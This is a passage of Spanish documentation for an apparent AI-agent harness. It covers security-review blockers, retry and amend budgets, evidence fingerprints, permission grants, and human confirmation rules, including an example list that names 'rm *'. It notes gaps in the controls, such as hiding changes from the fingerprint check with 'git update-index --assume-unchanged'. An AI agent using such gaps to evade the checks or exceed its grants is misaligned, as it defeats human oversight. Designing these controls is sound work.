    - Mira todo el texto, no sólo el primer tramo, y busca en él cada archivo que conoce como subcadena, completo o por sus finales después de una «/», con límites de ruta: no adivina la forma de una ruta (`Makefile`, `src/acción.ts`, `src/a=b.ts`, `posts.$id.tsx`, `src/run task.ts`, entre «» o «“”», en negrita, con `#L12` o con una flecha pegada). `src/lib.ts` o `src/b.ts.bak` no nombran a `src/b.ts`. No baja si nombra un archivo cambiado o el de un blocker anterior, escrito completo o corto, o si cita con línea un archivo que no está en HEAD. Ejemplo: «src/c.ts:4 · el sumidero ejecuta lo que recibe; lo dispara src/b.ts:10» sigue blocker si cambió `src/b.ts`, aunque `src/c.ts` no haya cambiado. Por eso el lente cita cada archivo del escenario.
    - Si no puede comparar (no encuentra el commit, Git falla o un blocker anterior no cita su archivo), no baja nada y el progreso lo dice: «sin comparación con la revisión anterior: no se baja ningún blocker».
    - Las rutas de los blockers anteriores se resuelven contra el árbol de HEAD y los archivos cambiados (un archivo borrado está entre los cambios). Una ruta corta vale por todas las que terminan así. Ejemplo: la base citó «store.ts:22» y ahora el lente cita «src/harness/store.ts:30»: es el archivo de un blocker anterior y no baja. Si un blocker anterior cita un archivo que no está en ninguno de los dos, no compara: «…un blocker anterior cita un archivo que no está en el árbol; no se baja ningún blocker».
    - Una revisión parcial no es base. Si alguna parte del diff quedó sin resultado o `unknown` (también un `unknown` que un blocker marcado volvió `fail`), la review se guarda con `partial` y la vuelta siguiente no compara. `partial` no cambia si frena: frena sólo si tiene un blocker sin aceptar, como cualquier otra. Lo que cambia es que no es base: «sin comparación con la revisión anterior: no revisó todas las partes del cambio; no se baja ningún blocker». Ejemplo: la parte 2 de 2 quedó sin resultado y la parte 1 tuvo un blocker. Tras el retry, un blocker nuevo «otro» en un archivo de la parte 2 sigue blocker: nadie la revisó.
    - Lo que una persona aceptó sobre la base llega al lente en `previous` con `accepted: true` y entero, sin el recorte de 500 caracteres, y el lente lo repite con su texto exacto si sigue. Su ruta vale como la escribió la persona: «store.ts:22» se resuelve contra el árbol. Si reaparece con el mismo texto (sin el prefijo de parte ni espacios de más), en archivos sin cambios y con clase `otro`, baja a aviso con el prefijo «bajado a aviso: repite en un archivo sin cambios un riesgo que aceptó una persona · …». La persona aceptó un texto, no un archivo: otro hallazgo en ese archivo, o el mismo dicho de otra forma, sigue blocker por ser el archivo de un blocker anterior. Ejemplo: la persona acepta «src/a.ts:1 · permiso abierto» sobre X; un gate rojo obliga a un amend y el contenido pasa a Y sin tocar `src/a.ts`. El mismo texto sobre Y avisa y no frena; «src/a.ts:40 · inyección…» frena. También vuelve a frenar si `src/a.ts` cambió, si es un secreto o una exfiltración, o después de un `retry`, que borra la aceptación. Sigue igual en los amends siguientes de la vuelta: si la base ya lo bajó como repetido y una persona aceptó ese texto en esta vuelta, se sigue reconociendo. Su archivo protege siempre la regla del blocker anterior, también después de un `retry` desde ese contenido: el retry borra la aceptación y el mismo texto vuelve a frenar. La aceptación en sí sigue valiendo sólo para X. La clase no se guarda en el estado.
    - Ejemplo: C1 cambia `value.cjs` y Seguridad marca un blocker ahí. Tras el retry, C2 toca sólo `extra.cjs`. Un blocker nuevo «otro» en `other.cjs:1` baja a aviso y `verified` llega al PR. En `extra.cjs` o en `value.cjs`, o con clase `secreto`, sigue blocker. Así cada vuelta revisa lo que cambió y no reabre lo ya juzgado: en #98, la vuelta 1 pidió dueño y permisos, y la 3, ACL y PID.
  - **Reintento por parte.** Cada parte es una llamada con plazo propio de 5 minutos y hasta 3 intentos, con 2 s y 4 s de espera entre ellos. La espera se corta si la persona cancela. Se reintenta sólo lo transitorio: un error de conexión (por ejemplo, «Unable to connect», `ECONNRESET`, `ECONNREFUSED`), un proveedor saturado (`overloaded`, 529, 5xx, rate limit, según el clasificador de Pi), o el plazo vencido. Un corte por longitud o un JSON inválido se reintenta una sola vez. No se reintentan cuota, facturación ni autenticación, ni la cancelación de la persona. Nunca se reintenta un veredicto válido, tampoco un `unknown` del modelo: eso sería tirar de nuevo el dado. El uso suma todos los intentos. Si el proveedor no responde ni al abort, se lo deja de esperar a los 10 s. Cada llamada admite hasta 16.384 tokens de salida, para modelos que piensan y responden con el mismo tope. Reintentar no repite efectos: el lente no tiene tools.
  - **Sin resultado.** Si se agotan los intentos, la parte queda `unknown` con `noResult` y un hallazgo con la causa por categoría, nunca el error crudo del proveedor, que iría al issue y al PR. Ejemplo: «parte 1/2 · Sin resultado del lente: conexión (3 intentos)». Las categorías son conexión, proveedor no disponible, tiempo agotado, respuesta cortada por longitud, formato inválido, cuota o facturación, autenticación y error del proveedor. Un lente cancelado o cuyo cambio se modificó durante la corrida también queda sin resultado. El lente entero queda sin resultado sólo si ninguna parte juzgó `unknown`; un `fail` de una parte sigue siendo `fail`. El progreso, la sección del issue y el PR lo muestran como «⚠️ unknown · sin resultado», y el `refuter` no lo recibe como hallazgo. El agente lo vuelve a correr antes de `verified`, porque no gasta veredictos; si vuelve a quedar sin resultado, queda como aviso. Un `fail` o un `unknown` juzgado por el lente no se repiten.
  - **Corrección liviana (`amend`).** Corrige sin gastar vuelta un D o un gate rojo (exit 1–125) sobre el contenido limpio, o un aviso de cualquier lente, también de Seguridad. El agente usa `amend` con el motivo: agrega un paso `C<n>` con su rojo, verde y commit, sin borrar evidencia ni revisiones. Después repite los D, el gate que falló, Seguridad y los lentes que no aprobaron limpio; un lente que aprobó limpio el contenido de partida vale y el PR lo marca «revisado antes de la corrección liviana». Hasta dos por vuelta, compartidos entre rojos y avisos: un aviso que queda va en el PR, y un rojo sin amend pide `retry`. Antes de un amend, el agente chequea que el arreglo no contradiga una decisión documentada (un comentario del código, AGENTS.md o docs/); si la contradice, lo deja como aviso.
    - Ejemplo: `npm test` falla por un fixture de la ayuda que el cambio dejó viejo. `amend` agrega C6 con su rojo, verde y commit, se repite `npm test` sobre el contenido nuevo y sigue siendo la misma vuelta. Antes, eso gastaba un retry (#99 gastó 2 de 3 así).
    - **Regla de gates.** Para cada gate corrido en la vuelta vale su última corrida sobre este contenido o, si no se repitió después de un amend, la última que pasó o falló de verdad (un rojo, un crash repetido o un corte en el tope). Ejemplo: un gate crasheó dos veces sobre A con 139 y el amend llevó a B: `verified` sobre B exige repetirlo. Una corrida interrumpida sobre este contenido frena hasta volver a correrla; una de un contenido anterior no cuenta. Ejemplo: `npm test` falló sobre A y el amend llevó a B: `verified` sobre B exige repetir `npm test`, porque el rojo de A manda mientras no se repita. Un rojo que no se reproduce al volver a correrlo no necesita amend: vale la última corrida. La guía de Verificar dice esta misma regla y un test la compara con el reducer.
    - **126/127.** El comando no existe o no es ejecutable: nunca corrió. No es un rojo del cambio ni cuenta como gate de la vuelta: se corrige el comando y se vuelve a correr. Un D de la receta con 126/127 tampoco es un rojo que justifique amend: el agente pausa con el motivo, porque hay que corregir la receta.
    - Se rechaza con un blocker de Seguridad sin aceptar (eso pide `retry`) y con una corrida interrumpida (sin código, por señal o por timeout): se vuelve a correr, con el `timeoutSeconds` que sugiere OMI. Hay dos excepciones: un crash repetido, que `amend` sí corrige, y un corte en el tope del host, que `amend` rechaza y pide `retry` (ver `retry` más abajo).
    - **Crash repetido.** Si un D o un gate muere dos veces seguidas por la misma señal (exit 128 o más) sobre el mismo contenido, es un crash del cambio y cuenta como rojo: `amend` lo corrige y, sin amends, `retry` abre la vuelta. Ejemplo: `npm run test:native` da 139 (SIGSEGV) dos veces sobre B. Antes quedaba sin salida: volver a correrlo daba lo mismo y `retry`, `amend` y `verified` se rechazaban. Una sola muerte, otra señal o un corte sin código que no sea el del tope del host se vuelven a correr.
    - Con un riesgo aceptado sobre ese contenido, un amend por avisos se rechaza: cambiaría el contenido y Seguridad lo tendría que volver a evaluar. Un D o un gate rojo sí se corrige.
    - Un lente sin resultado no es un hallazgo y tampoco justifica `amend`: se vuelve a correr.
  - **Sin tope de tamaño.** Si el diff no entra en una llamada, se reparte por archivo en partes. Un archivo más grande se corta por líneas, con una etiqueta por fragmento. El lente corre por parte, con los casos y la evidencia en cada una, y se combina: el peor veredicto gana (`fail`, `unknown`, `pass`) y se juntan los hallazgos con su parte. Nada se trunca en silencio.
  - **Presupuesto por llamada.** Cada llamada entra en 120.000 caracteres, medidos en el JSON que se manda: casos, alcance, precedentes, la revisión anterior de Seguridad, evidencia y su parte del diff. Si la evidencia completa no deja lugar para al menos 30.000 de diff, se resume de forma determinista y lo dice en `evidence.summarized`: por paso C el rojo y el verde acreditados (o los últimos), por caso D y por gate la última corrida, y cada salida con su cola y la marca «[recortado: N caracteres]». `omittedRuns` cuenta las corridas que no vinieron. Ejemplo: 5 pasos, un D y 2 gates × 3 vueltas con salidas de 12.000 (≈207 KB) y un diff de ≈600 KB van en 20 llamadas de hasta 120.000, con salidas de 4.000. Si ni resumida entra, primero se vacían los precedentes y la revisión anterior, con una nota. Si tampoco entra (por ejemplo, casos D enormes), el lente falla con un error explícito en vez de mandar una llamada que no entra.
  - **Corridas.** Un lente que falló no se repite sobre el mismo contenido, salvo que un `refuter` posterior apruebe: así un aviso no se borra repitiendo el lente. Un blocker de Seguridad sin aceptar no se esquiva: con él, ni el `pass` del refuter deja repetirlo. Por contenido, cada lente admite tres veredictos y diez corridas: una corrida sin resultado (cancelar, un error del proveedor) no gasta veredictos. Los reintentos de una parte son de la misma corrida.
- **PR:** sólo con cambio limpio y verificado y un SHA autorizado; con `push_pr: ask`, además, confirmación humana remota. Termina en un draft, o en uno por grupo con un stack; no mergea ni cierra el issue.

Dependencia bloqueante, información insuficiente, inferencia nueva o imposibilidad de verificar deben quedar como espera/pausa. Una base que se arma con un comando no es una espera: el agente la prepara con `setup`, en cualquier etapa activa hasta el PR draft. Ejemplo: un worktree nuevo sin `node_modules` corre `npm ci` en Explorar (sin preguntar sólo si lo permite v2 aceptada o su grant exacto vigente), vuelve a reproducir y registra `explored` de nuevo, sin `refresh`. Sólo queda como base faltante lo que un comando no resuelve, por ejemplo una credencial o un servicio externo.

## Evidencia y permisos

`omi_workflow` sólo recibe propuestas de artefactos y acciones. No acepta exit codes, aprobaciones humanas ni resultados de pruebas aportados por el modelo.

- Los comandos se ejecutan con `omi_workflow_check`. Ejecutar código del proyecto usa los permisos de tu usuario; no es una lectura inocua.
- La etiqueta (`setup`, `reproduction`, `red`, `green`, `verification`, `gate`) decide fase y evidencia, no autoriza. Primero prevalecen restricciones independientes y confirmaciones sensibles. Después puede reutilizarse un **grant humano del comando EXACTO** para este trabajo/pedido. **Sin Foundations v2 aceptada, nada pregunta** (el default). **Con v2 y la lista `confirmar` vacía, tampoco**: no hay patrón que contrastar. Con reglas, sin grant, sintaxis no soportada o match de patrón siempre pide sí, y sólo una línea SIMPLE no coincidente corre sola; receta humana/auto no neutraliza esta precedencia.
- Si hace falta, OMI ofrece **Sí**, **No** y **Editar reglas**, sin consentimiento preseleccionado. Con un comando simple suma **Sí, y no volver a preguntar por «prefijo \*» en este repo** (ver abajo). Muestra comando, checkout, repo, KB/producto y alcance. PgUp/PgDn desplaza el detalle TUI sin ocultar decisiones; RPC usa selector nativo. Sin UI no concede permisos.
  - **Sí** guarda el grant en el trabajo, ligado a id de trabajo + hash del pedido + comando. Sobrevive a `/reload`, `resume`, aprobar receta y `replan`; cambiar pedido o `refresh` lo invalida. No toca KB, no usa prefijos/globs ni autoriza otros trabajos.
  - **Sí, y no volver a preguntar** (pedido del dueño, 2026-11-24, como en Claude Code) guarda el prefijo del comando para el repo, en esta máquina: `<OMI_HOME>/agent/command-allow`, por KB, producto y repo. No toca la KB. Desde ahí, un comando SIMPLE que empieza con ese prefijo, token por token, corre sin preguntar, también en otros trabajos y aunque coincida con una regla de `confirmar`. Nunca cubre un comando compuesto ni las confirmaciones obligatorias de OMI (merge, workflows, deploy, secretos). Sin Foundations aceptada, o con la lista vacía, no hace falta: ahí no pregunta nada. El prefijo es programa y subcomando; con `npm`, `pnpm`, `yarn` o `bun` seguidos de `run`, `exec`, `x` o `dlx`, también el script, y con `-m`, el módulo. Ejemplos: `git log --oneline -5` → `git log *`; `npm run typecheck` → `npm run typecheck *`; `python3 -m pytest x` → `python3 -m pytest *`. `git log *` cubre `git log` y `git log --stat`, no `git logs` ni `git log | head`. No se ofrece sin subcomando (`git`), con una opción en su lugar (`git -c x fetch`, `node -e x`) ni con un envoltorio (`env`, `sudo`, `xargs`, `timeout`…): cubrirían demasiado. Hasta 100 por repo. Si el archivo no se puede leer, agregar o quitar falla sin pisarlo. Se ven en la pestaña OMI, bajo Foundations, y se quitan en el bloque **Comandos** de `/omi-foundations` («¿Qué comandos ya no te preguntan en este repo?» → Revisar): se marcan los que se quitan y Guardar los borra.
  - **Editar reglas** abre la guía con el borrador vigente, sin excepciones automáticas, escrituras ni grants. Sólo Guardar explícitamente modifica la configuración. Cerrar la edición, incluso guardando, **NO ejecuta el comando pendiente**: hay que reintentarlo para evaluar de nuevo. En RPC esta edición exige abrir la TUI; no hay fallback a JSON ni permiso temporal.
  - **No**, Esc, cerrar, respuesta desconocida o error no ejecutan ni conceden grants. Un guardado parcial informa si la KB pudo guardar o si también quedó aceptado localmente, sin ejecutar ni inventar éxito. No se reintenta un envío después de cancelar.
  - Se revalida el trabajo durable antes de guardar/aceptar o ejecutar: una decisión vieja tras pausa o cambio de otra ventana no vale.
  Ejemplo: con `git push *`, ser D5 no autoriza `npm run typecheck && git push origin main`; `npm run typecheck` solo corre sin preguntar, o reutiliza su grant humano exacto.
- Setup corre en cualquier etapa activa hasta el PR draft, también antes de aprobar la receta, con la misma autorización. Nunca acredita una prueba y sus errores se muestran.
- Después del PR draft (PR draft abierto, Review, Land, Ship, o con el PR adoptado), `omi_workflow_check` sólo corre durante una corrección en curso: una ronda de `/omi-work fix` o un fix-forward en su checkout. Así un setup no es un camino para disparar workflows por fuera del lifecycle. Ejemplo: con el PR adoptado en Review, `setup` con `gh workflow run claude-review.yml -f pr=8` se rechaza sin ejecutar y guía a `/omi-work review`. Con la corrección ya verificada y el push todavía sin hacer, tampoco corre.
- Fuera de Implementar, un setup prepara lo que Git ignora (por ejemplo, `node_modules`). Si cambia archivos versionados, no ignorados o HEAD, devuelve un error. No se revierte solo; el cambio queda a la vista en `git status`. Es una detección con el fingerprint, no un sandbox: un comando autorizado que le esconde cambios a Git (por ejemplo, con `git update-index --assume-unchanged`) no se detecta.
- La reproducción corre en Explorar, Resolver inferencias (donde se puede volver a registrar `explored`) y Diagnóstico.
- El runner registra salida acotada a 12.000 caracteres, exit code, interrupción, HEAD, fingerprint y tiempos. No imprime el entorno ni mensajes internos potencialmente sensibles del backend. La salida del propio programa puede contener datos sensibles: no autorizar comandos que revelen secretos.
- Un rojo que pasa, comando ausente, cancelación o contenido modificado durante el comando no se convierte en prueba válida. Los intentos fallidos quedan registrados sin habilitar pasos.
- El fingerprint representa contenido cambiado desde la base y archivos nuevos no ignorados, incluidos modos/eliminaciones/symlinks. Permanece estable al hacer stage/commit del mismo contenido.
- Las pruebas de cada paso y su commit deben coincidir. La verificación final debe corresponder al contenido actual; un verde histórico o un comando distinto no alcanza.
- Hay 3 retry por trabajo. La vuelta 0 es la pasada inicial y cada `retry` abre la siguiente, hasta la vuelta 3. El cuarto `retry` ya no abre vuelta: el host deja el trabajo esperando con «Se agotaron las vueltas; se necesita intervención humana». La cuenta sale del estado (`roundBudget`), la misma que aplica el reducer, y se ve en la línea «Presupuesto: vuelta 2 de 3 · queda 1 retry · amends 2 de 2»: en el contexto del agente, en `/omi-work status` y en el detalle del progreso. Con el PR adoptado no hay línea: la corrección post-PR tiene su propio presupuesto.
- `retry` es para un blocker de Seguridad sin aceptar, o para un D o un gate rojo sin amend disponible (ya se usaron los dos, o el checkout está sucio y amend no puede). Con el contenido limpio vale la última corrida de cada D y de cada gate sobre ese contenido, como en `amend`: un rojo ya corregido o que no se reprodujo no pide vuelta. Si sólo hay avisos, o si un amend alcanza, `retry` se rechaza y apunta a `amend`. Si lo único que no pasó quedó interrumpido o es un comando ausente (126/127), `retry` también se rechaza con el mismo texto que `amend`: se vuelve a correr o se corrige el comando. Cortado con el tope del host (1800 s), más tiempo no hay: ese corte cuenta como rojo y `retry` sigue; `amend` lo rechaza con ese mismo motivo. Cuenta sólo si el host lo marcó al guardar la salida («[OMI: cortado por el tope del host de 1800 s]»), porque Pi lo cortó con el tope: 1800 s de reloj por un Esc o una laptop suspendida no alcanzan. Ejemplo: en la vuelta 3 de 3, `npm test` se corta a los 240 s; antes `retry` dejaba el trabajo con las vueltas agotadas, ahora pide volver a correrlo. Con el checkout sucio, `retry` no trae el contenido y vale toda la vuelta. Los topes de evidencia y de lentes siguen pidiendo `retry` o `refresh`. Con 0 retry, el agente usa `retry` igual si sigue un bloqueo: así frena el host, no una pausa.
- `pause` es sólo para una decisión humana concreta, y su motivo la nombra: qué hay que decidir y entre qué opciones. Ejemplo: «aceptar o no el riesgo de `src/a.ts:12`». No se pausa por contar vueltas ni por algo que un paso pendiente, `retry` o `amend` todavía resuelven. En #98 el agente pausó con un retry disponible, y en #99 pausó sin implementar C8.
- Con Dudas en decidir para la etapa (ver [Dudas por etapa](#dudas-por-etapa)), `pause` no pausa: OMI responde «No se pausó…», anota la duda para el PR y el agente sigue con la opción recomendada. Por eso, con Dudas en decidir, el aviso de un blocker de Seguridad que no aplica no pide pausar: pide seguir con `retry`, y al agotar las vueltas decide Al rendirse.
- Un blocker de Seguridad que no aplica (ya estaba en `main`, queda fuera del modelo de amenazas o contradice una decisión documentada) no gasta la vuelta: el agente pausa nombrando la decisión y una persona lo acepta con `/omi-work accept-risk`. Si las vueltas se agotaron sólo por ese blocker, aceptarlo las destraba. Un D o un gate rojo sobre el contenido las deja agotadas; uno interrumpido no, porque no es un rojo: el agente lo vuelve a correr. Un crash repetido o un corte marcado en el tope del host sí son rojos y también las dejan agotadas.
- Con 0 retry y un problema real, una persona suma una vuelta con `/omi-work extra-round`. Ejemplo: #99, en la vuelta 3 de 3 con C8 pendiente, pasa a 3 de 4; con `resume` retoma C8.
- Reintentar invalida pruebas activas y conserva sus resultados en un archivo de intentos anteriores; no pueden acreditar la nueva vuelta. Los pasos ya commiteados siguen hechos y la vuelta agrega un paso de corrección `C<n>` que cubre todos los D, con su propio rojo, verde y commit. Ese paso conserva la aprobación porque usa los mismos casos y comandos aprobados; su título lo escribe el agente y la persona no lo aprueba aparte. Se mantiene la aprobación sólo si pedido, receta y spec son exactamente los mismos.
- Cambiar el pedido invalida receta/aprobación/pruebas cuando se contrasta con GitHub, en los checkpoints de inicio/retoma, planificación, aprobación y publicación. El contraste ignora la sección del harness: escribirla, o que alguien la toque, no invalida nada.
- Si el alcance cambia en el chat, lo dicho vale: el agente lo registra como acuerdo con la cita textual de la persona, o le pide el sí en la TUI, y rehace la receta (ver «El chat como autorización»). No hace falta editar el issue ni `refresh`, y el cambio no pasa como un ajuste silencioso del Cómo.

Mientras el flujo está activo, shell arbitrario, tools desconocidas y operaciones OMI no están habilitadas por el harness. `omi_ask` sí, en toda etapa, cuando la sesión la ofrece (sólo con la TUI interactiva): preguntarle a la persona no cambia nada. La excepción es Dudas en decidir para la etapa del trabajo activo: ahí OMI rechaza la llamada con «No se preguntó…», anota la duda (la pregunta y su recomendada) y el agente sigue con la recomendada. Fuera de un trabajo del harness, `omi_ask` no cambia. Su respuesta es un dato, no un acuerdo del chat ni un permiso: no sirve como cita de `agreed`, no aprueba la receta ni autoriza comandos. Las inferencias siguen respondiéndose con `omi_workflow` `ask`. Por la misma regla, el agente tampoco puede guardar ni borrar en la KB (`mcp__harness_kb__guardar` y `borrar`, también desde un subagente): Foundations lo edita una persona. Edit/write requieren receta aprobada y C activo, con paths relativos dentro del checkout (sin `~` ni `file://`, que Pi expandiría afuera) y sin metadata Git ni rutas evidentes de secretos. La sesión las lista mientras la implementación esté abierta (trabajo activo y receta aprobada) y quede un C por hacer: entre el commit de un C y el `step` del siguiente siguen a la vista y la llamada se rechaza con la llamada que activa el C que sigue. Ejemplo: con C3 commiteado, un `edit` responde «necesita un C activo. Llamá omi_workflow con action step e id C4…». Así las tools del modelo ya no cambian dos veces por paso. Sí salen del listado, y vuelven después, cuando el trabajo queda esperando una decisión o en pausa. Fuera de Implementar no se listan. Código como `credentials.ts` y plantillas como `.env.example` sí se pueden editar. El commit del paso trata sus paths como literales, no como pathspecs. Las tools conservan el pipeline y hooks de Pi. **No es una frontera de seguridad:** comparte usuario, filesystem y credenciales; un comando aprobado ejecuta código arbitrario con esos permisos. No reemplaza aislamiento del sistema operativo ni los guardrails de OMI. Las reglas del proyecto prevalecen.

### Cola de checks y timeouts

Dos worktrees del mismo repo que corren la suite completa a la vez se frenan entre sí. En #98 y #99, `npm test` tardó de 3,5 a 6 min, el agente pidió timeouts de 110 y 240 s y dos corridas murieron sin código.

- **Qué espera turno.** Un check pesado: un gate o un setup sin historia, o un comando que alguna vez tardó 30 s o más (también uno interrumpido). Sólo una corrida completa prueba que un comando es liviano: un `npm test` cortado a los 5 s por un Esc no le saca el turno al siguiente. Completa es una que terminó sola y pasó, o que falló después de 30 s o más: un `npm test` que falla a los 4 s por un import roto no llegó al final, así que no lo vuelve liviano ni baja el piso de timeout. La duración sale de la evidencia guardada (`finishedAt − startedAt`) del mismo comando exacto, de cualquier vuelta. Un setup no se guarda en el estado: el host recuerda en memoria lo que tardó cada setup de la sesión, por trabajo (hasta 50). Así sólo el primer setup completo de un comando espera turno; si pasó en menos de 30 s, los siguientes no. Uno que falla antes de 30 s no deja historia, y el siguiente también espera. Ejemplo: `npm ci` de 5 s espera la primera vez detrás del `npm test` de otro worktree y después ya no. Al reabrir OMI esa memoria se pierde y el primero vuelve a esperar.
- **Cómo espera.** El turno es `<commonDir>/omi/check-turn.lock` (en este repo, `.git/omi/check-turn.lock`), 0600, con PID, host, worktree, etiqueta y comando. Se toma antes de la foto del checkout: una espera larga no invalida el fingerprint y `startedAt` cuenta desde que el comando corre. Reintenta cada 1 s. El progreso dice a quién espera: «Esperando turno de checks · npm test en issue-98». Esc cancela sin correr el comando ni registrar evidencia.
- **Cuándo se retira.** Es cortesía, no un lock de integridad. A diferencia del lock del estado (`store.ts`, que jamás se roba por edad ni por PID), se retira si su PID ya no existe en el mismo host o si lleva 15 min sin liberarse: equivocarse sólo hace correr dos checks a la vez. Un dueño de otro host sólo se retira por edad. Si a los 15 min de espera el turno sigue renovado, el check corre igual.
- **Falla abierta.** Con un enlace o algo que no es un archivo común en esa ruta, un error de disco o la espera agotada, el check corre sin turno y lo dice. Quien espera nunca crea archivos.
- **Avisos,** al final de la salida del check:
  - «Esperó menos de 1 min el turno de checks del repo: lo tenía npm test en issue-98.»
  - «Se retiró el turno de checks del repo que tenía npm test en issue-98: su proceso ya no existe.»
  - «Se retiró el turno de checks del repo que tenía npm test en issue-98: llevaba 15 min o más sin liberarse.»
  - «Esperó 15 min el turno de checks del repo y corre igual: lo sigue teniendo npm test en issue-98.»
  - «El turno de checks del repo (<ruta>) es un enlace o no es un archivo común: corre sin turno y no lo toca.»
  - «No se pudo usar el turno de checks del repo (<motivo>): corre sin turno.»
- **Sin latido.** Un check de más de 15 min pierde el turno ante el próximo que espera, y los dos corren a la vez. Retirar tiene una ventana entre leer y borrar: en el peor caso, también corren dos a la vez.
- **Timeout informado.** Sin `timeoutSeconds`, el default es 300 s. Uno menor que 1,5× la última corrida completa del mismo comando sube a ese piso, con tope de 1800 s, y la salida lo dice. Cuenta también un setup de la sesión: la suite corrida como setup antes del último C le da el piso al gate de Verificar. Ejemplo: «timeoutSeconds 240 → 360: la última corrida completa de este comando tardó 240 s; el host deja 1,5× de margen.».
- **Corte por tiempo.** Si Pi lo corta, la corrida queda interrumpida: no cuenta como completa. La salida sugiere el doble del usado o 1,5× lo conocido (también lo medido como setup), con tope de 1800 s. Ejemplo: «Se cortó por tiempo a los 240 s. No cuenta como corrida completa: quedó interrumpida. Volvé a correrlo con timeoutSeconds: 480.». Con el tope ya usado, no sugiere más tiempo: un D o un gate cuentan como rojo y piden `retry`; un gate o un setup se parten en comandos más chicos, y un D, cuyo comando fija la receta, se pausa con el motivo.
- Un binario anterior no conoce el turno: corre sin esperar, como antes. Un PID reusado o un cambio de hostname en macOS hacen esperar hasta 15 min.

## El chat como autorización

Lo que la persona escribe en el chat vale como autorización de alcance. Ejemplo: «sumá también que `other.cjs` devuelva 2».

1. El agente llama a `omi_workflow` con `action: "agreed"`, `quote` (un fragmento textual del mensaje, sin comillas), `agreement` (lo acordado) y `replan` (si cambia la receta). Sin `quote`, OMI le pregunta a la persona en la TUI («Confirmar acuerdo de alcance», con lo acordado y si rehace la receta). El sí se guarda con la cita fija «Sí en la TUI», que el modelo no puede citar del chat; un no o Esc no registra nada y cierra el turno. Antes de preguntar se validan las precondiciones (pausa, vueltas agotadas, replan con el checkout sucio). Sin UI, sin `quote` es error. Nunca se le pide a la persona escribir una frase para citarla, y la respuesta a una inferencia (`omi_workflow` `ask`) ya es su decisión: no se confirma de nuevo. Pedido del dueño (2026-11-28), tras #102.
2. OMI busca la cita en los mensajes de la persona de la rama actual de esta sesión. Compara sin distinguir espacios ni saltos de línea. No cuentan el texto del modelo, los resultados de tools (tampoco una respuesta de `omi_ask`) ni los mensajes que manda una extensión (por ejemplo, el arranque del harness). Una cita que no aparece se rechaza y no se anota nada. La cita tiene que tener al menos 3 palabras o 15 letras o números: un fragmento trivial («ok», «dale», «a») aparece en cualquier mensaje y se rechaza.
3. El acuerdo queda en el estado, en la sección del issue (enseguida; con `replan`, la receta figura «en revisión» hasta el nuevo sí), en la revisión de la receta y en el PR draft. OMI lo muestra en la TUI al registrarlo.
4. Con `replan`, si ya había receta, se vuelve a Preparar receta. Siguen valiendo la exploración, las respuestas, los acuerdos y los commits. La aprobación, los pasos y las pruebas de la receta anterior pasan a intentos anteriores, y la base explorada pasa a ser el código actual, el de los pasos commiteados. Por eso un `replan` pide el checkout limpio: con cambios sin commitear el acuerdo se rechaza sin cambiar nada, porque en Preparar receta el agente ya no podría commitearlos. Ejemplo: a mitad de un paso, el agente commitea el paso activo con sus verdes y vuelve a pedir el acuerdo; si el paso no llega al verde por lo que cambia el alcance, deshace sus cambios con edit hasta dejar el checkout limpio. O lo registra sin `replan`. La receta nueva se aprueba como cualquier otra. Antes de la receta, el acuerdo sólo se anota y el agente lo usa al planificar. Con las vueltas de corrección agotadas, un acuerdo sin `replan` también sólo se anota y uno con `replan` se rechaza: un acuerdo del chat no reinicia las vueltas ni levanta el bloqueo; eso lo hace una persona con `/omi-work refresh`.

La verificación prueba que la persona escribió esas palabras, no que el resumen del agente las interprete bien. Por eso el acuerdo se muestra entero, con su cita, y un cambio de receta vuelve a pedir el sí. Los acuerdos sobreviven a `refresh`: son palabras de la persona, no del pedido. Para retirarlo, se dice en el chat.

## Foundations: comandos y permisos por repo

Foundations es la configuración del harness para un repo: **patrones que requieren confirmación humana**, no una lista de comandos permitidos. Lo decide la persona en la KB de Harness. Sólo aplica al harness; no cambia el bash del chat general ni `/settings` de Pi. No es la etapa Fundación ni un sandbox.

Sin Foundations v2 aceptada, nada pregunta: los tres puntos van en `auto` y ningún comando pide sí. Foundations sirve para poner en `ask` los que quieras y para listar los comandos que piden confirmación. Ejemplo: `"confirmar": ["git push *"], "politica": { "arranque": "auto", "receta": "ask", "push_pr": "ask" }` arranca solo y corre `npm test` sin preguntar, pero te muestra la receta, pide el sí antes de `git push origin main` y antes del push del PR.

### Dónde vive

- En las **perillas** del producto, en la KB (`harness-kb`), dentro de un bloque `omi-foundations`. El resto del documento de perillas es de otros usos y no se toca.
- El producto es el nombre del repo de `origin` en github.com. Ejemplo: `github.com/chichex/omi-code` → producto `omi-code`.
- Tiene que estar en tus productos de la KB (`mis_productos`). Si no, no hay Foundations: vale el default (todo `auto`).
- El bloque declara su `repo`. Sólo aplica si coincide con `origin`: dos repos con el mismo nombre (`chichex/medicine`, `pramaestudio/medicine`) tienen un bloque cada uno. Un trabajo cuyo issue es de otro repo usa el default: todo `auto`.

### Formato

JSON estricto, en una cerca con info string exacta `omi-foundations`:

````md
## Foundations de omi · chichex/omi-code

```omi-foundations
{
  "version": 2,
  "repo": "chichex/omi-code",
  "confirmar": ["git push *", "npm publish", "rm *"],
  "politica": { "arranque": "ask", "receta": "ask", "push_pr": "ask" }
}
```
````

- `version`: únicamente `2`. `repo`: `owner/name` en minúsculas. Sin campos extra ni defaults implícitos.
- `confirmar`: hasta **100 reglas**, únicas exactas, de **1–2000 unidades UTF-16** (`string.length`). Sin espacios en extremos. Una cadena vacía en JSON es inválida; la lista vacía sí es válida y guardar/aceptar advierte que **ningún comando del proyecto pide confirmación por ESTA política, tampoco uno compuesto**. Pedido del dueño (2026-11-24): antes, con la lista vacía, un comando compuesto pedía sí aunque `git push origin main` simple ya corriera solo.
- Se rechazan exactamente Unicode **Cc, Cf, Zl, Zp y U+E0100..U+E01EF**: incluye tabs, LF/CR, bidi y ancho cero. Errores por regla/línea con escape visible, nunca controles activos en la terminal.
- `politica`: sólo `arranque`, `receta`, `push_pr`, con `ask|auto`. Se retiraron la allowlist `comandos` y `fuera_de_catalogo`.
- Hash canónico de versión, repo, reglas ordenadas y políticas: reordenar/reformatear no cambia identidad; cambiar contenido, repo o políticas sí.
- Ausente, inválido u obsoleto (v1): no vale. Rige la última v2 aceptada o, sin ninguna, el default: nada pregunta. JSON roto, cerca sin cerrar, bloques duplicados o repo ilegible nunca se leen como una lista vacía aceptada ni se sobrescriben a ciegas.

### Matcher y puerta sintáctica conservadora

